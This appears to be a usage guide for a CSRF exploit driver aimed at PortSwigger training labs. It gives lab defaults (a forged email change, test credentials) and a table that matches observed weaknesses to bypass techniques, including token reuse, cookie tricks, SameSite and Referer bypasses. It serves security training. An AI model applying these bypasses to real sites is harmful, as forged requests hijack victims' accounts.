# CSRF

```
python -m lib.csrf.driver <lab-url> <exploit-url> --bypass <name>
```
Delivers to the victim on run; the lab solves itself. Defaults are tuned to the PortSwigger labs 
`--action /my-account/change-email`, `--field email=attacker@evil-user.net`, 
`--token-name csrf`, `--cookie-name csrfKey`, `--token-path /my-account`, 
`--login wiener peter`, `--login-path /login`
`--redirect /post/comment/confirmation`, `--redirect-param postId`, `--traversal 1/../..`, 
override each that differs on the target.

## Pick `--bypass` — resend the sensitive request (e.g. change-email) in Burp Repeater

Every bypass needs `--action` (the target endpoint) and `--field` (the forged values); 
**Also set** lists only what each one needs on top.

| Observation.                                          | Bypass            | Also set |
|-------------------------------------------------------|-------------------|----------|
| drop `csrf` param → accepted                          | `missing`         | — |
| POST→GET (token present) → accepted                   | `method`          | — |
| token from another session → accepted                 | `reuse`           | `--token-name`, `--token-path`, `--login`, `--login-path` |
| token rejected only when `csrfKey` cookie changes     | `cookie-key`      | `--token-name`, `--cookie-name`, `--token-path`, `--login`, `--login-path` |
| body `csrf` only checked against the `csrf` cookie    | `cookie-dup`      | `--token-name` |
| SameSite Lax; GET accepted via `_method=POST`         | `method-override` | — |
| SameSite Strict; on-site client-side redirect gadget  | `client-redirect` | `--field …submit=1`, `--redirect`/`--redirect-param`/`--traversal` |
| Referer checked only when present                     | `referer-absent`  | — |
| Referer passes if it *contains* the domain            | `referer-broken`  | — |

`--payload '<html>'` ships a fully custom body; `--no-deliver` only stores.